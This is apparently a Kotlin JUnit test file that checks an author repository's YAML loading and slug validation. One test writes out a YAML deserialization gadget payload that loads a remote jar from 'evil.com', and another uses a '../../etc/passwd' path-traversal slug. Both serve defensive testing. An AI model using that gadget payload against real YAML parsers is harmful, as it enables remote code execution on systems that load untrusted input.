package io.github.rygel.fragments

import kotlinx.coroutines.test.runTest
import org.junit.jupiter.api.Assertions.assertEquals
import org.junit.jupiter.api.Assertions.assertFalse
import org.junit.jupiter.api.Assertions.assertThrows
import org.junit.jupiter.api.Assertions.assertTrue
import org.junit.jupiter.api.BeforeEach
import org.junit.jupiter.api.Test
import org.junit.jupiter.api.io.TempDir
import java.io.File
import java.nio.file.Path

class FileSystemAuthorRepositoryTest {
    @TempDir
    lateinit var tempDir: Path

    private lateinit var repository: FileSystemAuthorRepository

    @BeforeEach
    fun setUp() {
        repository = FileSystemAuthorRepository(tempDir)
    }

    @Test
    fun safeConstructorPreventsArbitraryObjectInstantiation() {
        val maliciousYaml =
            """
            slug: test
            name: test
            bio: !!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://evil.com/exploit.jar"]]]]
            """.trimIndent()
        val authorsDir = File(tempDir.toFile(), "authors")
        authorsDir.mkdirs()
        val authorFile = File(authorsDir, "evil.author.yml")
        authorFile.writeText(maliciousYaml)

        runTest {
            val authors = repository.getAll()
            assertTrue(
                authors.none { it.slug == "test" && it.bio is javax.script.ScriptEngineManager },
                "SafeConstructor should prevent arbitrary Java object instantiation via !! tags",
            )
        }
    }

    @Test
    fun rejectsAuthorSlugWithPathTraversal() {
        val author = Author(id = "evil", slug = "../../etc/passwd", name = "Evil")
        assertThrows(IllegalArgumentException::class.java) {
            runTest { repository.register(author) }
        }
    }

    @Test
    fun rejectsAuthorSlugWithSpecialCharacters() {
        val author = Author(id = "test", slug = "hello world!", name = "Test")
        assertThrows(IllegalArgumentException::class.java) {
            runTest { repository.register(author) }
        }
    }

    @Test
    fun rejectsAuthorSlugWithDotDotSegment() {
        val author = Author(id = "dotdot", slug = "..", name = "DotDot")
        assertThrows(IllegalArgumentException::class.java) {
            runTest { repository.register(author) }
        }
    }

    @Test
    fun clearOnlyDeletesAuthorFiles() =
        runTest {
            val authorsDir = File(tempDir.toFile(), "authors")
            authorsDir.mkdirs()
            val keepFile = File(authorsDir, "important-notes.txt")
            keepFile.writeText("do not delete me")
            val authorFile = File(authorsDir, "test.author.yml")
            authorFile.writeText("slug: test\nname: Test")

            repository.clear()

            assertTrue(keepFile.exists(), "Non-author file should not be deleted")
            assertFalse(authorFile.exists(), "Author file should be deleted")
        }

    @Test
    fun acceptsValidAuthorSlug() =
        runTest {
            val author = Author(id = "john", slug = "john-doe", name = "John Doe")
            repository.register(author)

            val result = repository.getBySlug("john-doe")
            assertEquals("John Doe", result?.name)
        }

    @Test
    fun acceptsSingleWordSlug() =
        runTest {
            val author = Author(id = "alice", slug = "alice", name = "Alice")
            repository.register(author)

            val result = repository.getBySlug("alice")
            assertEquals("Alice", result?.name)
        }
}
